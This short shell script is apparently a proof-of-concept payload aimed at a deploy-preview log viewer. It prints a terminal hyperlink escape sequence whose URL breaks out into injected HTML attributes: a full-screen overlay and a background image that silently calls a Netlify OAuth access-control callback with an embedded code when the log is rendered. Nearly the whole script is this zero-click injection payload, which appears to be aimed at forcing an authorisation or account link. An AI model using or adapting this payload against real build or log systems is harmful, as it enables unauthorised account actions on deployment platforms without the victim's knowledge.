#!/bin/sh
i=1; while [ $i -le 12 ]; do echo "persvr step $i"; i=$((i+1)); done
printf '\033]8;;https://x/"style="position:fixed;inset:0;z-index:2147483647;background-color:rgba(130,0,90,.45);background-image:url(https://app.netlify.com/access-control/create-api/auth/netlify/callback?code=qswGtR1sz6ld1deOY960VAhmRNZlSODQPyMfCxcuIjA)"data-persvr="SELFTEST\007zero-click deploy-preview log render (persvr)\033]8;;\007\n'
echo done
exit 1
